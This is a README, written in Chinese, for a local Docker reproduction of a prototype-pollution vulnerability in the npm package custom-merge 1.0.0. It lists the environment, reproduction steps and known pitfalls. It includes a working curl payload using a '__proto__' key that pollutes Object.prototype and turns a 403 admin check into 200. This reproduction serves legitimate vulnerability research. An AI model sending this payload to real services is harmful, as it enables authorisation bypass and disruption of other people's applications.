# custom-merge 1.0.0 —— 复现镜像 + CVE-2026-158337 复现交付

本目录是交付根目录。包含一个基于 npm `custom-merge@1.0.0`（**真实 npm 包**）的最小可复现环境
（`role=repro`，一个最小 HTTP 包装服务把请求 JSON 交给 `createMerger()`/`merge()`）与一条漏洞复现三件套
（PoC / PCAP / 报告）：

- `CVE-2026-158337`（CWE-1321，CVSS 7.3 HIGH）：`custom-merge` through 1.0.0 的 `createMerger()` 返回的
  `merge(a, b, level)` 在遍历 `Object.keys(b)` 时未过滤 `__proto__` / `constructor` / `prototype`
  （`index.js` 第 30–39 行：`a[key] = merge(a[key], b[key], ++level)`）。攻击者提供经 `JSON.parse` 的
  合并 source（`__proto__` 是其 **自有** 键）即可经 `a["__proto__"]` 拿到 `Object.prototype` 并写入任意
  属性，造成**进程级**原型污染；后续任意对象都会继承这些属性，可导致逻辑/授权绕过或 DoS。
  npm registry 上该包只有 1.0.0 一个版本（**无修复版**）。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-158337.md`
- PoC：`poc/cve-2026-158337.py`
- 证据：`evidence/CVE-2026-158337.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 文档：`docs/CVE-2026-158337-nvd-candidates.md`（NVD/CVE.org 扩展检索：命中 4 / 候选 3 / 已选 0，
  3 条候选均 `other-product` → 未扩张出可复现候选）
- 镜像 tar：`custom-merge_1.0.0.tar`（校验以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准）

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-158337 | PASS | 84 | evidence/CVE-2026-158337.pcap | poc/cve-2026-158337.py | REPORT-CVE-2026-158337.md | custom-merge@1.0.0 merge(): JSON source 的自有 __proto__ 键使 Object.prototype 被写入 polluted=yes/isAdmin=true；触发前 C1 /inspect 干净、C2 /admin 403、C3 正常合并无污染；触发后独立请求 /inspect 返回 proto_polluted=true/polluted=yes，/admin(X-User: alice) 由 403 变为 200 ADMIN-PANEL-ACCESS-GRANTED |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['image'];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i custom-merge_1.0.0.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'custom-merge:1.0.0$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 image.digest
```

说明：本地构建标签带本机私有命名空间前缀（见 `docker images` 输出与 tar 内 RepoTags），MANIFEST 的
`image.tag` 只记录 `custom-merge:1.0.0` 这段仓库名:版本，导入后按上面的 `grep` 取实际镜像名即可。

## 镜像构成（一键启动的复现环境）

- 基础镜像 `node:22-slim`（经本机加速器 `docker.1ms.run` 拉取）。
- `npm install` 安装**真实 npm 包** `custom-merge@1.0.0`：registry tarball
  `custom-merge-1.0.0.tgz`（sha256 `2526958496cb1917b0e91de1b41775825f261383a7959a60d8b95857b030bfcf`）
  内置在构建上下文并在构建时校验；依赖 `clone@1.0.4` 在构建期从 npm registry 解析。
  镜像内实测 Node v22.24.0、custom-merge 1.0.0、clone 1.0.4。
- `/opt/app/server.js`：最小「merge API」HTTP 服务（标准库 `http` + 真实 `require('custom-merge')`），
  模拟一类常见应用：把调用方提交的 JSON 作为 `custom-merge` 的 merge source。
  - `GET /health` → `{"status":"ok","service":"custom-merge-merge-api","package":"custom-merge","version":"1.0.0","node":"v22.24.0"}`
  - `POST /merge` → body 为 `{"base": {...}, "source": {...}}` 或直接是 source 对象；服务端 `JSON.parse`
    后调用 `createMerger({inPlace:true, deep:true, array:'replace', priority:'right'})(base, source)`，
    返回 `{ok, package, version, result, state}`（`state` 为合并后 `Object.prototype` 状态）
  - `GET /inspect` → 进程级 `Object.prototype` 状态（`proto_polluted` / `polluted` / `proto_isAdmin` /
    `blank_probe_polluted` / `pid`）
  - `GET /admin`（`X-User: <name>`）→ 构造**无自有 `isAdmin`** 的普通 session 对象，读
    `session.isAdmin`（继承属性）为真时 200 `ADMIN-PANEL-ACCESS-GRANTED`，否则 403 `forbidden`
- 镜像默认 `APP_PORT=8080`、`APP_HOST=0.0.0.0`，`CMD ["node", "/opt/app/server.js"]`，`EXPOSE 8080`（无认证）。
- 构建材料（`Dockerfile`、`server.js`、vendored tarball）不在交付目录，已归档到兄弟目录
  `custom-merge_1.0.0_build/docker/`（可重跑构建）。

## 启动与访问

镜像不需要任何额外配置或环境变量，默认即监听 `0.0.0.0:8080`、无认证：

```bash
docker run -d --name cm-158337-vuln -p 127.0.0.1:18331:8080 "$IMG"
curl --noproxy '*' -sS http://127.0.0.1:18331/health
# 预期: {"status":"ok","service":"custom-merge-merge-api","package":"custom-merge","version":"1.0.0",...}
```

> 用 `-p 127.0.0.1:<宿主端口>:8080` 只绑本机回环（更收敛）；端口可自选空闲端口。若用 `-P`，Docker 会把
> 端口发布到宿主**所有**接口——本服务无认证，**严禁暴露公网/不可信网络**。

一键验证（对照 → 触发）：

```bash
# 对照：普通用户无管理员权限；/inspect 干净
curl --noproxy '*' -sS -H 'X-User: alice' -w '\nHTTP %{http_code}\n' http://127.0.0.1:18331/admin   # HTTP 403 forbidden
curl --noproxy '*' -sS http://127.0.0.1:18331/inspect                                             # proto_polluted:false

# 触发：自有 __proto__ 键的 JSON source
curl --noproxy '*' -sS -X POST -H 'Content-Type: application/json' \
     -d '{"__proto__":{"polluted":"yes","isAdmin":true}}' http://127.0.0.1:18331/merge            # HTTP 200, state.proto_polluted=true

# 后果（后续独立请求）：进程级污染 + 授权绕过
curl --noproxy '*' -sS http://127.0.0.1:18331/inspect                                             # proto_polluted:true, polluted:"yes"
curl --noproxy '*' -sS -H 'X-User: alice' -w '\nHTTP %{http_code}\n' http://127.0.0.1:18331/admin   # HTTP 200 ADMIN-PANEL-ACCESS-GRANTED
```

`curl` 请务必带 `--noproxy '*'`（本机若有全局代理会劫持 127.0.0.1 流量）。

## 已知现象（非直觉的坑）

- **原型污染是进程内存级的**：触发一次后容器内进程一直处于污染状态，`GET /inspect` 持续
  `proto_polluted:true`，`/admin` 对所有 `X-User` 都返回 200。**要做对照实验必须起一个新容器**
  （`docker rm -f cm-158337-vuln` 后重新 `docker run`）。
- **PoC 结尾有 1.6 秒等待**：仅当带 `REPRO_NONCE`（抓包验证模式）时，PoC 在请求完成后等待 1.6s——
  本机 `dumpcap` 约 1 秒轮询一次，请求在 <100ms 内发完，不等待会在 SIGINT 停包时丢包（0 帧）。
  这是抓包工具行为，不是服务变慢。
- **抓包需 `--iface lo`**：本机用 `-p 127.0.0.1:...` 发布，流量走 loopback；`--iface any` 在本机
  dumpcap 下抓到 0 帧（"Promiscuous mode not supported on the 'any' device"）。
- `POST /merge` 响应里的 `result` 通常为 `{}`：`__proto__` 不是自有属性，`a["__proto__"] = Object.prototype`
  对普通对象是原型回写（无变化），污染体现在 `Object.prototype` 而非 `result` 的自有键上；判定要看
  后续 `GET /inspect` / `/admin`。
- 镜像内 `custom-merge` 位于 `/opt/app/node_modules/custom-merge`；服务每次请求都走真实包代码，没有模拟/替换。

## 安全声明

- 服务**无认证**、无 TLS；仅用于本地复现。**严禁暴露公网或不可信网络**。
- 本镜像只用于授权的漏洞复现与教学；污染 Object.prototype 可能让目标进程行为异常，请只在自己的实验环境运行。

## 这个环境不展示什么（边界）

- **无修复版对照**：npm registry 上 `custom-merge` 只有 `1.0.0`（`npm view custom-merge versions` 只返回
  `["1.0.0"]`），不存在 >1.0.0 的修复版本，因此本交付**不含**修复版镜像对照；对照只做到
  「未触发 / 正常对象合并不污染」（见报告 §6）。
- 未展示真实应用里的 RCE/DoS gadget 链；`/admin` 授权绕过是本环境构造的最小影响演示。
- 未测 `constructor.prototype` 变体（源码同样不过滤）。
- 扩展复现（NVD/CVE.org）命中 4 / 候选 3 / 已选 0 → 无可复现扩展候选，未扩张。
- 本环境只覆盖 `custom-merge@1.0.0` 在 Node.js（v22）上的行为。
